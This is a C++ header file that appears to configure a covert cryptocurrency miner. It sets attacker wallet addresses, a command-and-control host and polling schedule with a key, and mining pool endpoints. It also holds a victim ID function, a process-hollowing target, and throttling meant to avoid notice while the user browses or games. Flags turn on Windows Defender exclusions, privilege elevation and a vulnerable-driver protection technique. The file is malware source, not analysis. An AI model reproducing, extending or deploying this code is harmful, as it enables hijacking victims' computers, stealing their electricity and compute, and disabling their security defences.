#pragma once
#include <string>
#define WALLET_PRL   L"prl1p7pmp52dk5rle9qahp7s3ttwml3adj254ukm9ynnhfw68lne5ztpsmc4pls"
#define WALLET_XMR   L"43ikuAwXqhXU79XktMAr5oASKQ7x655FGgvVHYpFp9uuftNytsDcBAjNMnNxARB94vhQRhbqocRumJN1rmXgQs2g5CMsmBG"
#define WORKER_TAG   L"c1"
#define CFG_HOST     L"prljack-c2.fghsgh102.workers.dev"   // set to your worker host
#define CFG_PATH     L"/cfg.txt"
#define C2_PATH      L"/cmd"
#define C2_MIN_S     480
#define C2_MAX_S     720
#define C2_TIMEOUT_S 12
#define C2_KEY_HEX L"8f3a1c2d4e5b6a7c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2c"

#define POOL_GPU1    L"stratum+tcp://global.pearlfortune.org:8888"
#define POOL_GPU2    L"stratum+tcp://prl.2miners.com:1818"
#define POOL_CPU1    L"stratum+ssl://pool.hashvault.pro:443"
#define POOL_CPU2    L"stratum+ssl://xmr-eu1.nanopool.org:14433"

// --- symbols previously supplied by the missing payload.h / poly.h ---
#define BUILD_TAG    "p1"
#define MTX          L"Global\\WB-6F1C2A90"
#define MTX_G        L"Global\\WBG-6F1C2A90"
#define EVT          L"Global\\WBE-6F1C2A90"

#ifndef RAW_SIZE
#define RAW_SIZE     0        // 0 = trust the decrypted length
#endif
#ifndef HDR_LEN
#define HDR_LEN      0x400
#endif
#ifndef JUNK_SIZE
#define JUNK_SIZE    0x2000
#endif

// hollow target preference: ctfmon first, RuntimeBroker no longer default

std::wstring CfgVictimId();

#define PCT_DEFAULT  35
#define PCT_BROWSE   50
#define PCT_GAME     20
#define PCT_IDLE     100
#define CPU_ACTIVE   50
#define CPU_IDLE     80
#define BATT_FLOOR   25
#define INTENSITY_MAX 31

#define DEBOUNCE_MS  45000
#define COOLDOWN_MS  180000
#define IDLE_FULL_S  600

#define HAVE_DRIVER        0
#define ADD_DEFENDER_EXCL  1
#define USE_ELEVATION      1
#define MIN_BUILD          19041

#define HAVE_BYOVD         1
#define BYOVD_PROTECT      1

static inline int ClampCpuPct(int pct, int cores) {
    int cap = cores * 100;
    return pct > cap ? cap : pct;
}
static inline int PctToIntensity(int pct) {
    int v = (pct * INTENSITY_MAX + 50) / 100;
    return v < 1 ? 1 : (v > INTENSITY_MAX ? INTENSITY_MAX : v);
}
// PJ_PATCH_APPLIED v1
